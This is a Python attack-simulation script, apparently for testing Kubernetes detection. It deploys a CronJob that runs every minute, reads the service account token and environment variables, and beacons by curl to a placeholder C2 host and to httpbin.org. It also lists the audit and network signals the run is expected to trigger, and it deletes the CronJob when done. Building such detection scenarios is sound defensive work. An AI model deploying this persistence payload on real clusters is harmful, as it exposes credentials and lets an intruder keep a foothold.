"""
s13_cronjob_persistence.py — T1053.007 Scheduled Task/Job
==========================================================

Атакующий создаёт CronJob для закрепления (persistence) в кластере.
CronJob запускается каждую минуту, читает sensitive data (SA token, env)
и пытается отправить outbound HTTP к C2 серверу.

Реальные аналоги: TeamTNT, Hildegard botnet (persistence через CronJobs).

Ожидаемые сигналы:
  Audit:    feat_new_pod_count периодически (1 pod/min × 5 мин = 5)
  Audit:    feat_total_events всплеск (CronJob/Job/Pod create events)
  Network:  feat_external_egress (outbound HTTP каждую минуту)
  Metrics:  feat_pods_running периодические пики
"""

import subprocess
import time

ATTACK_DURATION = 330  # 5.5 минут — гарантируем 5 CronJob executions
CRONJOB_NAME = "attack-persistence-cron"

CRONJOB_MANIFEST = f"""
apiVersion: batch/v1
kind: CronJob
metadata:
  name: {CRONJOB_NAME}
  labels:
    app: {CRONJOB_NAME}
    attack-scenario: s13-cronjob-persistence
spec:
  schedule: "*/1 * * * *"
  successfulJobsHistoryLimit: 5
  failedJobsHistoryLimit: 3
  jobTemplate:
    spec:
      backoffLimit: 0
      ttlSecondsAfterFinished: 120
      template:
        spec:
          restartPolicy: Never
          containers:
          - name: payload
            image: curlimages/curl:latest
            command:
            - /bin/sh
            - -c
            - |
              echo "[persist] CronJob execution at $(date -u +%Y-%m-%dT%H:%M:%SZ)"
              echo "[persist] Reading service account token..."
              TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null || echo "no-token")
              NS=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace 2>/dev/null || echo "unknown")
              echo "[persist] Namespace: $NS, Token length: $(echo -n $TOKEN | wc -c)"

              echo "[persist] Collecting environment..."
              env | head -20

              echo "[persist] Attempting C2 callback..."
              curl -s --max-time 3 -X POST http://attacker-c2.example.com/beacon \
                -H "Content-Type: application/json" \
                -d "{{\\"ns\\":\\"$NS\\",\\"time\\":\\"$(date -u +%s)\\"}}" || true

              curl -s --max-time 3 http://httpbin.org/post \
                -d "beacon=$(date -u +%s)&ns=$NS" || true

              echo "[persist] Execution complete."
            resources:
              requests:
                cpu: "50m"
                memory: "32Mi"
              limits:
                cpu: "100m"
                memory: "64Mi"
"""


def run(namespace: str = "default", dry_run: bool = False):
    print(f"[S13] Deploying CronJob '{CRONJOB_NAME}' in namespace '{namespace}'...")
    print(f"      Schedule: */1 * * * * (every minute)")
    print(f"      Duration: {ATTACK_DURATION}s ({ATTACK_DURATION // 60}m)")

    _kubectl_apply(CRONJOB_MANIFEST, namespace, dry_run)

    if dry_run:
        print(f"[DRY] Would wait {ATTACK_DURATION}s for CronJob executions")
        return

    print("[S13] CronJob created. Waiting for executions...")
    print(f"      Watch: kubectl get jobs -n {namespace} -w")

    # Мониторим количество Job'ов каждые 30 секунд
    start = time.time()
    while time.time() - start < ATTACK_DURATION:
        elapsed = int(time.time() - start)
        result = subprocess.run(
            ["kubectl", "get", "jobs", "-n", namespace,
             "-l", f"app={CRONJOB_NAME}",
             "-o", "jsonpath={.items[*].metadata.name}"],
            capture_output=True, text=True
        )
        jobs = result.stdout.strip().split() if result.stdout.strip() else []
        print(f"      [{elapsed:3d}s] Active jobs: {len(jobs)}")
        time.sleep(30)

    print("[S13] Attack duration passed. Cleaning up...")
    cleanup(namespace)


def cleanup(namespace: str = "default"):
    print(f"[S13] Deleting CronJob {CRONJOB_NAME} and related Jobs...")
    subprocess.run(
        ["kubectl", "delete", "cronjob", CRONJOB_NAME, "-n", namespace,
         "--ignore-not-found"],
        capture_output=True
    )
    # Delete orphaned jobs
    subprocess.run(
        ["kubectl", "delete", "jobs", "-n", namespace,
         "-l", f"app={CRONJOB_NAME}", "--ignore-not-found"],
        capture_output=True
    )
    print("[S13] Cleanup done.")


def _kubectl_apply(manifest: str, namespace: str, dry_run: bool):
    cmd = ["kubectl", "apply", "-n", namespace, "-f", "-"]
    if dry_run:
        print(f"[DRY] kubectl apply -n {namespace} -f - <<EOF\n{manifest}\nEOF")
        return
    result = subprocess.run(cmd, input=manifest.encode(), capture_output=True)
    if result.returncode != 0:
        raise RuntimeError(f"kubectl apply failed: {result.stderr.decode()}")
    print(f"      {result.stdout.decode().strip()}")
